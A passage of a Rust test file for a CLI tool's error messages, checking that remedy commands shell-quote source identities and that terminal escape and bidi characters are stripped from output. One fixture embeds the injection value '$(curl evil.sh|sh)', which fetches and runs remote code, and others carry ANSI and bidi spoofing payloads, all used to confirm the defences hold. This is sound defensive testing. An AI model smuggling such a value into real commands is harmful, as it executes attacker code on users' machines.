    /// shipping `skills/x$(curl evil.sh|sh)/SKILL.md`). Before the fix, the
    /// identity was interpolated bare into the backticked command, so pasting
    /// mind's own advice ran the attacker's payload. This asserts the
    /// occurrence inside the backticked command is quoted and the payload
    /// cannot break out of it.
    #[test]
    fn learn_no_match_message_shell_quotes_the_source_identity_in_the_command() {
        // spec: CLI-225 CLI-236
        let evil = "github.com/o/r#skills/x$(curl evil.sh|sh)";
        let msg = learn_no_match_message("review", evil);

        assert!(
            msg.contains(&format!(
                "mind probe --source {} --no-tui",
                shell_quote(evil)
            )),
            "the printed remedy must carry the shell-quoted identity: {msg}"
        );
        assert!(
            !msg.contains("--source github.com/o/r#skills/x$(curl evil.sh|sh) --no-tui"),
            "the identity must never appear bare (unquoted) inside the runnable command: {msg}"
        );

        // Belt-and-braces: run the exact quoted form the message carries
        // through a real shell and confirm the embedded `$(...)` never
        // executes -- it must round-trip byte-for-byte instead.
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        let quoted = shell_quote(evil);
        let output = Command::new("sh")
            .arg("-c")
            .arg(format!("printf '%s' {quoted}"))
            .output()
            .expect("sh -c must run");
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            evil,
            "the shell must see the identity back exactly as given, proving the \
             embedded `$(...)` was passed through literally rather than executed"
        );
    }

    /// The prose mentions of `pattern` and `source_name` (outside the
    /// backticked command) stay bare, matching pinned text 3: only the
    /// command occurrence needs quoting, and quoting the prose too would make
    /// the message harder to read for the common (non-hostile) case.
    #[test]
    fn learn_no_match_message_leaves_prose_mentions_bare() {
        // spec: CLI-236
        let msg = learn_no_match_message("review", "my-source");
        assert!(
            msg.contains("--learn pattern 'review' matches no item in source 'my-source'"),
            "{msg}"
        );
        assert!(
            msg.contains("run `mind probe --source 'my-source' --no-tui` to list what it offers"),
            "{msg}"
        );
    }

    /// L4(a): the `--add-root` caveat is part of the pinned message text --
    /// the flag only takes effect at the meld that first registers a source,
    /// so after a `--learn` miss (which happens on an already-registered
    /// source) it is silently ignored unless the caller unmelds first.
    #[test]
    fn learn_no_match_message_states_the_add_root_ordering_caveat() {
        // spec: CLI-236
        let msg = learn_no_match_message("review", "my-source");
        assert!(
            msg.contains(
                "needs `--add-root <dir>` at the meld that registers the source \
                 (`unmeld` first if it is already melded)"
            ),
            "{msg}"
        );
    }

    /// M1/CLI-236: the message points at `mind probe --source <name> --no-tui`
    /// (which lists what a source OFFERS), never `mind recall` (which lists
    /// what is INSTALLED and, after a no-match, would report an empty listing
    /// that contradicts the message's own claim).
    #[test]
    fn learn_no_match_message_never_suggests_recall() {
        // spec: CLI-236
        let msg = learn_no_match_message("review", "my-source");
        assert!(!msg.contains("mind recall"), "{msg}");
        assert!(msg.contains("mind probe --source"), "{msg}");
    }

    // HARN-1/HARN-4: the new lobe-related errors render actionable messages
    // (the kind/preset list and the add-needs-a-target hint).
    #[test]
    fn lobe_errors_render_actionable_messages() {
        // spec: HARN-1
        // spec: HARN-4
        let unknown_kind = MindError::UnknownKind {
            kind: "wizard".into(),
        }
        .to_string();
        assert!(unknown_kind.contains("wizard"), "{unknown_kind}");
        assert!(
            unknown_kind.contains("skill") && unknown_kind.contains("tool"),
            "UnknownKind must list the valid kinds: {unknown_kind}"
        );

        let unknown_preset = MindError::UnknownPreset {
            name: "emacs".into(),
        }
        .to_string();
        assert!(unknown_preset.contains("emacs"), "{unknown_preset}");
        // spec: HARN-4 -- the real presets, every one of the table's names.
        assert!(
            unknown_preset.contains("gemini, codex, universal, devin, devin-cli, windsurf"),
            "UnknownPreset must list the valid presets: {unknown_preset}"
        );
        assert!(
            !unknown_preset.contains("antigravity"),
            "UnknownPreset must not mention removed presets: {unknown_preset}"
        );

        let needs_target = MindError::LobeTargetRequired.to_string();
        assert!(
            needs_target.contains("path") && needs_target.contains("--preset"),
            "LobeTargetRequired must mention both a path and --preset: {needs_target}"
        );
    }

    // HARN-1: parse_kinds rejects the first unknown string with UnknownKind and
    // accepts a well-formed list in order.
    #[test]
    fn parse_kinds_accepts_known_rejects_unknown() {
        // spec: HARN-1
        let ok = ItemKind::parse_kinds(&["skill".into(), "agent".into(), "rule".into()]).unwrap();
        assert_eq!(ok, vec![ItemKind::Skill, ItemKind::Agent, ItemKind::Rule]);

        let err = ItemKind::parse_kinds(&["skill".into(), "wizard".into()]).unwrap_err();
        assert!(
            matches!(err, MindError::UnknownKind { ref kind } if kind == "wizard"),
            "the first unknown kind must surface as UnknownKind: {err:?}"
        );
    }

    #[test]
    fn namespace_locked_displays_items_and_forget_hint() {
        // spec: NS-30 CLI-161 - the lock error names the source, lists every
        // installed item, and directs the user to `mind forget` before changing
        // the namespace.
        let e = MindError::NamespaceLocked {
            src_name: "github.com/acme/agents".into(),
            items: vec!["skill:review".into(), "agent:dev".into()],
        }
        .to_string();
        assert!(e.contains("github.com/acme/agents"), "{e}");
        assert!(
            e.contains("skill:review") && e.contains("agent:dev"),
            "must list every installed item: {e}"
        );
        assert!(e.contains("forget"), "must direct the user to forget: {e}");
        assert!(e.contains("namespace"), "must mention the namespace: {e}");
    }

    #[test]
    fn hook_failed_displays_identity_and_command() {
        // spec: HOOK-30
        let e = MindError::HookFailed {
            event: "install",
            label: "install".into(),
            identity: "github.com/acme/tools".into(),
            command: "make install".into(),
            status: None,
            reason: "boom".into(),
            streamed: false,
        };
        let msg = e.to_string();
        assert!(msg.contains("github.com/acme/tools"), "msg: {msg}");
        assert!(msg.contains("make install"), "msg: {msg}");
        assert!(msg.contains("boom"), "msg: {msg}");
    }

    // Display names the hook's own event, not a hardcoded "install", so a
    // failing uninstall or build hook is not reported as an install one.
    #[test]
    fn hook_failed_displays_its_own_event_not_hardcoded_install() {
        // spec: HOOK-30
        let e = MindError::HookFailed {
            event: "uninstall",
            label: "uninstall".into(),
            identity: "github.com/acme/tools".into(),
            command: "make uninstall".into(),
            status: None,
            reason: String::new(),
            streamed: true,
        };
        let msg = e.to_string();
        assert!(
            msg.starts_with("uninstall hook for source 'github.com/acme/tools'"),
            "message must lead with the uninstall event: {msg}"
        );
        // Note "uninstall hook" itself contains "install hook", so the check
        // that this is not the install message has to be anchored.
        assert!(
            !msg.starts_with("install hook"),
            "message must not report an uninstall hook as an install one: {msg}"
        );
    }

    // A source hook carries an author-chosen label (its `[[hooks]].name`, or
    // the command itself when it has none, HOOK-51), which is what the output
    // frame is headed with. The message names both: the event says what failed,
    // the quoted label says which frame to look at. Without the event a source
    // install hook with no name would report as "'exit 1' hook", naming the
    // command twice and the lifecycle event not at all.
    #[test]
    fn hook_failed_names_both_event_and_label_when_they_differ() {
        // spec: HOOK-30
        let e = MindError::HookFailed {
            event: "install",
            label: "exit 1".into(),
            identity: "github.com/acme/tools".into(),
            command: "exit 1".into(),
            status: None,
            reason: String::new(),
            streamed: true,
        };
        let msg = e.to_string();
        assert!(
            msg.starts_with("install hook 'exit 1' for source 'github.com/acme/tools'"),
            "message must name the event and the frame's label: {msg}"
        );
    }

    // spec: HOOK-30
    // A silent hook failure (no stdout/stderr) must render "(no output)" so the
    // error message does not point at framed output blocks that were never printed.
    #[test]
    fn hook_failed_silent_exit_renders_no_output() {
        let e = MindError::HookFailed {
            event: "install",
            label: "install".into(),
            identity: "github.com/acme/tools".into(),
            command: "exit 1".into(),
            status: None,
            reason: String::new(),
            streamed: false,
        };
        let msg = e.to_string();
        assert!(
            msg.contains("(no output)"),
            "silent failure must say '(no output)', not 'see the hook's output above': {msg}"
        );
        assert!(
            !msg.contains("see the hook"),
            "must not point to framed output when nothing was printed: {msg}"
        );
    }

    // spec: HOOK-30
    // A hook failure with stderr content must include that content in the message,
    // not the "(no output)" fallback.
    #[test]
    fn hook_failed_with_stderr_renders_stderr_not_no_output() {
        let e = MindError::HookFailed {
            event: "install",
            label: "install".into(),
            identity: "github.com/acme/tools".into(),
            command: "make install".into(),
            status: None,
            reason: "some diagnostic".into(),
            streamed: false,
        };
        let msg = e.to_string();
        assert!(
            msg.contains("some diagnostic"),
            "stderr content must appear in the message: {msg}"
        );
        assert!(
            !msg.contains("(no output)"),
            "must not say '(no output)' when stderr was captured: {msg}"
        );
    }

    // spec: HOOK-30
    // When a hook produced output that was already streamed to the terminal
    // (`streamed` true), HookFailed must say "its output, if any, is in the frame above" rather
    // than the misleading "(no output)" -- even when stderr is empty, because
    // the diagnostics were already visible on screen.
    #[test]
    fn hook_failed_with_streamed_points_at_the_frame_not_no_output() {
        let e = MindError::HookFailed {
            event: "install",
            label: "install".into(),
            identity: "github.com/acme/tools".into(),
            command: "make install".into(),
            status: None,
            reason: String::new(),
            streamed: true,
        };
        let msg = e.to_string();
        assert!(
            msg.contains("its output, if any, is in the frame above"),
            "streamed=true must point at the frame: {msg}"
        );
        assert!(
            !msg.contains("(no output)"),
            "must not say '(no output)' when output was already shown: {msg}"
        );
        // Identity and command must still appear.
        assert!(
            msg.contains("github.com/acme/tools"),
            "missing identity: {msg}"
        );
        assert!(msg.contains("make install"), "missing command: {msg}");
    }

    // NS-43 / NS-45: SkillCollision lists all conflicting items, names the
    // existing source for each, and suggests --namespace with the repo name.
    #[test]
    fn skill_collision_renders_conflict_list_and_namespace_hint() {
        // spec: NS-43 NS-45
        let e = MindError::SkillCollision {
            conflicts: vec![
                (
                    "skill".into(),
                    "review".into(),
                    "github.com/acme/agents".into(),
                ),
                (
                    "rule".into(),
                    "style".into(),
                    "github.com/acme/rules".into(),
                ),
            ],
            suggested: "acme".into(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("name collision"),
            "must contain 'name collision': {msg}"
        );
        assert!(
            msg.contains("skill:review"),
            "must list skill:review: {msg}"
        );
        assert!(msg.contains("rule:style"), "must list rule:style: {msg}");
        assert!(
            msg.contains("github.com/acme/agents"),
            "must name the existing source: {msg}"
        );
        assert!(
            msg.contains("--namespace 'acme'"),
            "must suggest --namespace with the shell-quoted repo name (CLI-225): {msg}"
        );
    }

    // L18: `DuplicateItem` and `InvalidRoot` carry source-controlled fields
    // (`source_name`, `root`, `name`) that `main.rs` prints verbatim via
    // `eprintln!("error: {err}")`, so a hostile repo's own rejection must not
    // carry attacker escape bytes to the terminal.
    #[test]
    fn duplicate_item_and_invalid_root_sanitize_source_controlled_fields() {
        // spec: DSC-95
        let evil = "\x1b[31mevil\u{202E}".to_string();

        let dup = MindError::DuplicateItem {
            source_name: evil.clone(),
            kind: ItemKind::Skill,
            name: evil.clone(),
        }
        .to_string();
        assert!(!dup.contains('\x1b'), "must strip raw ESC: {dup:?}");
        assert!(!dup.contains('\u{202E}'), "must strip raw bidi: {dup:?}");
        assert!(dup.contains("evil"), "must still name the value: {dup}");

        let root = MindError::InvalidRoot {
            source_name: evil.clone(),
            root: evil,
        }
        .to_string();
        assert!(!root.contains('\x1b'), "must strip raw ESC: {root:?}");
        assert!(!root.contains('\u{202E}'), "must strip raw bidi: {root:?}");
        assert!(root.contains("evil"), "must still name the value: {root}");
    }

    // spec: HOOK-30
    // streamed=true takes priority over a non-empty stderr field (the field
    // is empty in production but this guards the priority rule explicitly).
    #[test]
    fn hook_failed_streamed_priority_over_stderr_content() {
        let e = MindError::HookFailed {
            event: "install",
            label: "install".into(),
            identity: "github.com/acme/tools".into(),
            command: "make install".into(),
            status: None,
            reason: "some content".into(),
            streamed: true,
        };
        let msg = e.to_string();
        assert!(
            msg.contains("its output, if any, is in the frame above"),
            "streamed=true must take priority: {msg}"
        );
        assert!(
            !msg.contains("(no output)"),
            "must not say '(no output)': {msg}"
        );
    }

    #[test]
    fn item_not_found_no_sources_hints_meld() {
        // When no sources are melded, the error must direct the user to `mind meld`
        // rather than `mind sync` (which would be useless with no sources).
        let e = MindError::ItemNotFound {
            query: "review".into(),
            sources: 0,
        }
        .to_string();
        assert!(e.contains("review"), "must include query: {e}");
        assert!(
            e.contains("meld"),
            "no-sources hint must mention `meld`: {e}"
        );
        assert!(
            !e.contains("sync"),
            "no-sources path must not suggest `sync`: {e}"
        );
    }

    // spec: CLI-179
    #[test]
    fn item_not_found_with_sources_hints_probe_not_sync() {
        // With sources present the hint directs the user to probe; sync is not
        // mentioned because syncing cannot surface an item that does not exist.
        let e = MindError::ItemNotFound {
            query: "review".into(),
            sources: 3,
        }
        .to_string();
        assert!(
            e.contains("no item matches 'review' across 3 melded source(s)"),
            "must include the query and source count: {e}"
        );
        assert!(e.contains("probe"), "must mention `probe`: {e}");
        // sync must not appear -- it cannot help a name that will never exist.
        assert!(
            !e.contains("sync"),
            "with sources must not mention `sync`: {e}"
        );
        // Must not suggest running `mind meld` (only appropriate when sources == 0).
        // The word "melded" may appear in the count phrase "across N melded source(s)".
        assert!(
            !e.contains("mind meld") && !e.contains("meld <"),
            "with sources must not suggest `meld`: {e}"
        );
    }

    // L17 (partial): a plain ASCII query gets no non-printing-character hint --
    // the hint only fires when it would actually explain something.
    #[test]
    fn item_not_found_plain_query_has_no_non_printing_hint() {
        // spec: DSC-95
        let e = MindError::ItemNotFound {
            query: "review".into(),
            sources: 1,
        }
        .to_string();
        assert!(
            !e.contains("non-printing"),
            "a plain query must not carry the non-printing-character hint: {e}"
        );
    }

    // L17 (partial): DSC-95 sanitizes an installed name's *display* (e.g. in
    // `recall`) while keeping the raw name as identity, so `mind recall` can
    // show what looks like `skill:review` while `mind forget skill:review`
    // (the sanitized text, typed back) fails with "not installed" -- an
    // unfalsifiable-looking contradiction unless the message explains why. A
    // ref carrying a character DSC-95 would strip gets a hint naming that
    // possibility.
    #[test]
    fn item_not_found_and_not_installed_hint_non_printing_characters() {
        // spec: DSC-95
        let evil = "review\u{200B}".to_string(); // zero-width space: invisible

        let not_found = MindError::ItemNotFound {
            query: evil.clone(),
            sources: 2,
        }
        .to_string();
        assert!(
            not_found.contains("non-printing"),
            "ItemNotFound must hint at a non-printing character: {not_found}"
        );

        let not_installed = MindError::NotInstalled { name: evil }.to_string();
        assert!(
            not_installed.contains("not installed"),
            "must still say 'not installed': {not_installed}"
        );
        assert!(
            not_installed.contains("non-printing"),
            "NotInstalled must hint at a non-printing character: {not_installed}"
        );
    }

    // U37: SourceNotFound must name the next command, mirroring ItemNotFound's
    // house style (CLI-179), so a typo'd source name points somewhere useful.
    #[test]
    fn source_not_found_hints_recall_sources() {
        let e = MindError::SourceNotFound {
            name: "jaemk/minds".into(),
        }
        .to_string();
        assert!(e.contains("jaemk/minds"), "must include the name: {e}");
        assert!(
            e.contains("mind recall --sources"),
            "must hint the exact next command: {e}"
        );
    }

    // L9: `SourceNotFound` is reachable both from an exact-name source lookup
    // and from a glob selector (`mind sync 'acme/*'`) that matched nothing.
    // The old wording ("no source named '{name}' is melded") asserts
    // something is literally *named* the given string -- false for a
    // selector, and it invites the reader to conclude glob selectors are
    // unsupported. The new wording must not claim anything is "named" the
    // selector.
    #[test]
    fn source_not_found_selector_wording_does_not_claim_a_name() {
        let e = MindError::SourceNotFound {
            name: "acme/*".into(),
        }
        .to_string();
        assert!(e.contains("acme/*"), "must include the selector: {e}");
        assert!(
            !e.contains("no source named"),
            "must not claim a selector is a literal name: {e}"
        );
        assert!(
            e.contains("no melded source matches"),
            "must phrase this as 'matches', covering both an exact name and a \
             selector without lying about either: {e}"
        );
    }

    // U37: UnknownLobe must likewise name the next command.
    #[test]
    fn unknown_lobe_hints_config_lobes_list() {
        let e = MindError::UnknownLobe {
            path: "/no/such/lobe".into(),
        }
        .to_string();
        assert!(e.contains("/no/such/lobe"), "must include the path: {e}");
        assert!(
            e.contains("mind config lobes list"),
            "must hint the exact next command: {e}"
        );
    }

    #[test]
    fn link_occupied_includes_force_hint() {
        // spec: LIFE-41 -- the `--force` remedy must be surfaced in the error.
        let e = MindError::LinkOccupied {
            path: "/home/user/.claude/skills/foo".into(),
        }
        .to_string();
        assert!(
            e.contains("--force"),
            "LinkOccupied must mention --force: {e}"
        );
        assert!(
            e.contains("/home/user/.claude/skills/foo"),
            "must include the path: {e}"
        );
    }

    #[test]
    fn digest_mismatch_includes_url_and_digests() {
        // spec: STO-47
        let e = MindError::DigestMismatch {
            url: "https://example.com/mind-0.1.0.tar.gz".into(),
            expected: "abc123".into(),
            actual: "def456".into(),
        }
        .to_string();
        assert!(e.contains("abc123"), "must include expected digest: {e}");
        assert!(e.contains("def456"), "must include actual digest: {e}");
        assert!(
            e.contains("https://example.com/mind-0.1.0.tar.gz"),
            "must include URL: {e}"
        );
    }

    #[test]
    fn signature_verification_failed_names_reason_and_kind() {
        // spec: STO-88
        let e = MindError::SignatureVerificationFailed {
            reason: "SignatureError: no matching signature".into(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("no matching signature"),
            "must include the reason: {msg}"
        );
        assert!(
            msg.contains("aborting"),
            "must say evolve is aborting: {msg}"
        );
        assert_eq!(e.kind(), "signature-verification-failed");
    }

    #[test]
    fn state_too_new_names_file_and_versions() {
        // spec: STO-51
        let e = MindError::StateTooNew {
            what: "sources.json",
            found: 3,
            supported: 1,
        }
        .to_string();
        assert!(e.contains("sources.json"), "must name the file: {e}");
        assert!(
            e.contains("uses schema version 3 but this mind only supports up to version 1"),
            "must name the found and supported versions: {e}"
        );
        // The remedy points at the actual self-update verb (`mind evolve`);
        // `mind upgrade` upgrades installed items, not the binary.
        assert!(e.contains("mind evolve"), "must suggest `mind evolve`: {e}");
        // L11: `mind evolve` alone strands a user whose state was written by a
        // locally built binary newer than the latest release (`evolve` would
        // just report "up to date"), so a second remedy names the real fix.
        assert!(
            e.contains("newer") && e.contains("that wrote it"),
            "must also suggest using the newer mind that wrote the state: {e}"
        );
    }

    // The self-update verb is `evolve`, not `upgrade` (which upgrades installed
    // items); the remedy must name the actual verb.
    #[test]
    fn incompatible_version_remedy_points_at_evolve() {
        // spec: DSC-40
        let e = MindError::IncompatibleVersion {
            source_name: "github.com/acme/agents".into(),
            required: "0.30.0".into(),
            running: "0.22.0".into(),
        }
        .to_string();
        assert!(e.contains("github.com/acme/agents"), "{e}");
        assert!(e.contains("0.30.0") && e.contains("0.22.0"), "{e}");
        assert!(
            e.contains("mind evolve"),
            "must suggest `mind evolve`, not `mind upgrade`: {e}"
        );
        assert!(
            !e.contains("upgrade mind"),
            "must not say 'upgrade mind' (upgrade upgrades items, not the binary): {e}"
        );
    }

    // spec: LIFE-46 CLI-225 -- the rename-collision refusal names both
    // colliding occupants and both real remedies, rather than reusing
    // `AmbiguousItem`'s "query"/"matches" phrasing (which implies a search the
    // user never performed) with no remedy at all. The forget remedy also
    // shell-quotes `key` (CLI-225); see
    // `upgrade_rename_collision_remedy_shell_quotes_the_forget_argument` below
    // for the full injection-inertness proof.
    #[test]
    fn upgrade_rename_collision_names_both_occupants_and_both_remedies() {
        let e = MindError::UpgradeRenameCollision {
            key: "skill:review".into(),
            existing_source: "github.com/acme/x".into(),
            incoming: "skill:jx:review".into(),
            incoming_source: "github.com/acme/y".into(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("skill:review"),
            "must name the target key: {msg}"
        );
        assert!(
            msg.contains("github.com/acme/x"),
            "must name the existing occupant's source: {msg}"
        );
        assert!(
            msg.contains("skill:jx:review"),
            "must name the incoming item: {msg}"
        );
        assert!(
            msg.contains("github.com/acme/y"),
            "must name the incoming item's source: {msg}"
        );
        assert!(
            msg.contains(&format!("mind forget {}", shell_quote("skill:review"))),
            "must give the forget remedy, shell-quoted per CLI-225: {msg}"
        );
        assert!(
            msg.contains("mind meld -N"),
            "must give the re-namespace remedy: {msg}"
        );
        // Must not be phrased as a user-typed query/match list (AmbiguousItem's
        // house style), since no query was ever typed here.
        assert!(
            !msg.contains("is ambiguous; matches:"),
            "must not reuse AmbiguousItem's query/matches phrasing: {msg}"
        );
        assert_eq!(e.kind(), "upgrade-rename-collision");
    }

    // M14: `UnsafeName`'s Display strips ANSI/control/bidi characters for
    // display (the pattern `unsafe_prefix_error_mentions_prefix` below pins
    // for `UnsafePrefix`) while still naming the value, and the cause list
    // covers a NUL byte and an empty name, not just path traversal --
    // `install.rs`'s raise site fires on all three, so a name that failed for
    // carrying a NUL must not be paired with a cause that plainly does not
    // apply to it.
    #[test]
    fn unsafe_name_error_strips_escape_and_bidi_characters_but_still_names_the_value() {
        // spec: NS-28
        let e = MindError::UnsafeName {
            name: "..\u{202E}\x1b[31m".into(),
        }
        .to_string();
        assert!(
            !e.contains('\x1b'),
            "must not carry the raw ESC byte: {e:?}"
        );
        assert!(
            !e.contains('\u{202E}'),
            "must not carry the raw bidi-override code point: {e:?}"
        );
        // The path-traversal prefix (the printable part of the payload) still
        // appears, so the value is nameable rather than fully swallowed.
        assert!(e.contains(".."), "must still name the value: {e}");
        // The cause list must cover NUL and empty, not just path traversal
        // (install.rs's raise site fires on all three).
        assert!(
            e.contains("NUL") && e.contains("empty"),
            "cause list must mention NUL and empty: {e}"
        );
        // Since stripping changed the displayed value, the message must say so.
        assert!(
            e.contains("stripped"),
            "must note the name was stripped for display: {e}"
        );
    }

    #[test]
    fn unsafe_prefix_error_mentions_prefix() {
        // spec: NS-28
        let e = MindError::UnsafePrefix {
            prefix: "../evil".into(),
        }
        .to_string();
        assert!(e.contains("../evil"), "must include the prefix: {e}");
    }

    // M13: a melded repo's `[source].prefix` reaches `UnsafePrefix`, so a
    // rejected prefix carrying a bidi-spoofing/ANSI payload must not be
    // interpolated raw into the rejection message itself -- otherwise the
    // rejection meant to stop the spoofing attempt becomes the delivery
    // mechanism for it. The cause list must also mention invisible/bidi/
    // zero-width characters generically (not a fixed enumeration), since the
    // blocked set lives in `sanitize.rs` and can grow.
    #[test]
    fn unsafe_prefix_error_strips_bidi_and_ansi_payload_from_the_prefix() {
        // spec: NS-28
        let e = MindError::UnsafePrefix {
            prefix: "\u{202E}\x1b[31mevil".into(),
        }
        .to_string();
        assert!(
            !e.contains('\x1b'),
            "must not carry the raw ESC byte: {e:?}"
        );
        assert!(
            !e.contains('\u{202E}'),
            "must not carry the raw bidi-override code point: {e:?}"
        );
        assert!(e.contains("evil"), "must still name the value: {e}");
        assert!(
            e.contains("an invisible, bidi, or zero-width character"),
            "cause list must mention invisible/bidi/zero-width characters: {e}"
        );
    }

    // spec: CLI-182
    // kind() returns stable, non-empty kebab-case slugs. Spot-check a
    // representative sample; the exhaustive match in the impl guarantees every
    // variant has a slug.
    #[test]
    fn kind_slugs_are_stable() {
        assert_eq!(
            MindError::ItemNotFound {
                query: "x".into(),
                sources: 0
            }
            .kind(),
            "item-not-found"
        );
        assert_eq!(
            MindError::DigestMismatch {
                url: "u".into(),
                expected: "e".into(),
                actual: "a".into()
            }
            .kind(),
            "digest-mismatch"
        );
        assert_eq!(
            MindError::SelfUpdatePolicy { detail: "d".into() }.kind(),
            "self-update-policy"
        );
        // spec: CLI-243
        assert_eq!(
            MindError::HomebrewManaged { path: "p".into() }.kind(),
            "homebrew-managed"
        );
        assert_eq!(MindError::HomeDirNotFound.kind(), "home-dir-not-found");
        assert_eq!(MindError::NestedInHook.kind(), "nested-in-hook");
        assert_eq!(MindError::GitNotFound.kind(), "git-not-found");
        assert_eq!(MindError::ReleaseAssetEmpty.kind(), "release-asset-empty");
        assert_eq!(MindError::LobeTargetRequired.kind(), "lobe-target-required");
        // spec: STO-87
        assert_eq!(
            MindError::ManifestJournal {
                path: "j".into(),
                reason: "r".into()
            }
            .kind(),
            "manifest-journal"
        );
        assert_eq!(
            MindError::RecoveryPending { path: "j".into() }.kind(),
            "recovery-pending"
        );
        // spec: LIFE-61
        assert_eq!(
            MindError::TransactionJournal {
                path: "j".into(),
                reason: "r".into()
            }
            .kind(),
            "transaction-journal"
        );
        // spec: HOOK-103 CLI-195 -- the two `hooks run` error variants carry
        // stable slugs.
        assert_eq!(
            MindError::BuildEventRequiresItemTarget.kind(),
            "build-event-requires-item-target"
        );
        assert_eq!(
            MindError::ItemsEventRequiresSourceTarget.kind(),
            "items-event-requires-source-target"
        );
        assert_eq!(
            MindError::HookAborted { label: "h".into() }.kind(),
            "hook-aborted"
        );
        // spec: HOOK-171 CLI-254
        assert_eq!(
            MindError::HookInterrupted {
                event: "install",
                label: "setup".into(),
                identity: "s".into(),
            }
            .kind(),
            "hook-interrupted"
        );
        assert_eq!(
            MindError::BadHistorySince { value: "x".into() }.kind(),
            "bad-history-since"
        );
        // spec: LNK-14 -- the malformed-item-link error carries a stable slug.
        assert_eq!(
            MindError::BadItemLink {
                url: "u".into(),
                reason: "r".into()
            }
            .kind(),
            "bad-item-link"
        );
        // spec: CLI-212 CLI-213 -- a gone linked source's clone carries its own
        // stable slug, distinct from the generic scan failures.
        assert_eq!(
            MindError::LinkedSourceGone {
                source_name: "s".into(),
                path: "p".into(),
            }
            .kind(),
            "linked-source-gone"
        );
        // spec: HOOK-107 -- "ran nothing because consent was unavailable"
        // carries its own stable slug, distinct from HookAborted.
        assert_eq!(
            MindError::HooksNotRun {
                target: "t".into(),
                event: "install".into(),
                skipped: 1,
                resolved: vec!["t".into()],
            }
            .kind(),
            "hooks-not-run"
        );
        // spec: PROF-8 -- the install-profile error variants carry stable slugs.
        assert_eq!(
            MindError::InvalidProfileName {
                name: "Bad".into(),
                reason: "r".into(),
            }
            .kind(),
            "invalid-profile-name"
        );
        assert_eq!(
            MindError::ProfileNotFound {
                profile: "p".into(),
                source_name: "s".into(),
                declared: vec![],
            }
            .kind(),
            "profile-not-found"
        );
        assert_eq!(
            MindError::ProfileFlagOnItemLink {
                flag: "--profile".into()
            }
            .kind(),
            "profile-flag-on-item-link"
        );

        // Every slug must be non-empty and kebab-case (lowercase, hyphens only).
        let samples: &[(&str, &MindError)] = &[
            (
                "item-not-found",
                &MindError::ItemNotFound {
                    query: "x".into(),
                    sources: 0,
                },
            ),
            ("home-dir-not-found", &MindError::HomeDirNotFound),
            ("git-not-found", &MindError::GitNotFound),
        ];
        for (expected, err) in samples {
            let slug = err.kind();
            assert_eq!(slug, *expected, "slug mismatch for variant");
            assert!(
                !slug.is_empty(),
                "slug must be non-empty for variant {expected}"
            );
            assert!(
                slug.chars().all(|c| c.is_ascii_lowercase() || c == '-'),
                "slug must be lowercase kebab-case: {slug}"
            );
        }
    }

    // ProfileNotFound lists the declared profiles, or says there are none, and
    // strips terminal escapes from the source-controlled source name.
    #[test]
    fn profile_not_found_lists_declared_or_says_none() {
        let listed = MindError::ProfileNotFound {
            profile: "full".into(),
            source_name: "o/r".into(),
            declared: vec!["basic".into(), "default".into()],
        }
        .to_string();
        assert!(listed.contains("'full'"), "{listed}");
        assert!(listed.contains("basic, default"), "{listed}");
        let none = MindError::ProfileNotFound {
            profile: "full".into(),
            source_name: "o/\u{1b}[31mr".into(),
            declared: vec![],
        }
        .to_string();
        assert!(none.contains("declares no profiles"), "{none}");
        assert!(
            !none.contains('\u{1b}'),
            "source name must be sanitized: {none}"
        );
    }

    // spec: PROF-8
    #[test]
    fn profile_flag_on_item_link_names_the_flag() {
        let msg = MindError::ProfileFlagOnItemLink {
            flag: "--all-profiles".into(),
        }
        .to_string();
        assert!(
            msg.starts_with("--all-profiles cannot be used with an item link"),
            "{msg}"
        );
    }

    // spec: PROF-14
    #[test]
    fn profile_errors_strip_escapes_from_every_echoed_field() {
        let e = MindError::InvalidProfileName {
            name: "\u{1b}[31mBad".into(),
            reason: "it is bad".into(),
        }
        .to_string();
        assert!(!e.contains('\u{1b}'), "{e:?}");
        assert!(e.contains("Bad") && e.contains("it is bad"), "{e}");

        let e = MindError::ProfileNotFound {
            profile: "\u{1b}[31mnope".into(),
            source_name: "\u{1b}[2Jo/r".into(),
            declared: vec!["a\u{1b}[0m".into(), "b".into()],
        }
        .to_string();
        assert!(!e.contains('\u{1b}'), "{e:?}");
        assert!(
            e.contains("declared profiles: a, b"),
            "declared list, in order: {e}"
        );
        assert!(e.contains("'nope'") && e.contains("'o/r'"), "{e}");

        // The no-declared branch sanitizes the queried profile as well.
        let e = MindError::ProfileNotFound {
            profile: "\u{1b}[31mnope".into(),
            source_name: "o/r".into(),
            declared: vec![],
        }
        .to_string();
        assert!(!e.contains('\u{1b}'), "{e:?}");
        assert!(e.contains("declares no profiles"), "{e}");
        assert!(!e.contains("declared profiles:"), "{e}");
    }

    // spec: CLI-212 CLI-213
    #[test]
    fn linked_source_gone_names_source_and_remedy() {
        // The message must name the source, the vanished path, and the exact
        // `unmeld` remedy so it is directly actionable.
        let e = MindError::LinkedSourceGone {
            source_name: "local/tmp/starter".into(),
            path: "/tmp/starter".into(),
        };
        let msg = e.to_string();
        assert!(
            msg.contains("local/tmp/starter"),
            "must name the source: {msg}"
        );
        assert!(msg.contains("/tmp/starter"), "must name the path: {msg}");
        assert!(
            msg.contains("mind unmeld 'local/tmp/starter'"),
            "must give the copy-pasteable, shell-quoted unmeld remedy (CLI-225): {msg}"
        );
    }

    // spec: HOOK-107 HOOK-106
    #[test]
    fn hooks_not_run_names_target_count_and_remedy() {
        let e = MindError::HooksNotRun {
            target: "myrepo".into(),
            event: "install".into(),
            skipped: 2,
            resolved: vec!["myrepo".into()],
        };
        let msg = e.to_string();
        assert!(msg.contains("myrepo"), "must name the target: {msg}");
        assert!(msg.contains('2'), "must name the skipped count: {msg}");
        // spec: HOOK-106 -- every resolved identity is shell-quoted (single
        // quotes) before it lands in the printed command, even one with no
        // metacharacters, since quoting is applied unconditionally rather than
        // only when something "looks dangerous" (`shell_quote`).
        assert!(
            msg.contains("mind hooks run 'myrepo' --event install --accept-hooks=install"),
            "must give the copy-pasteable, shell-quoted remedy: {msg}"
        );
    }

    /// HOOK-106: the remedy re-selects the event the run selected. Without the
    /// `--event` segment the printed command re-runs the source's INSTALL
    /// hooks, which is different code than the uninstall hooks that were
    /// skipped -- a silent substitution for anyone who copy-pastes it.
    // spec: HOOK-106
    #[test]
    fn hooks_not_run_remedy_carries_the_selected_event() {
        let e = MindError::HooksNotRun {
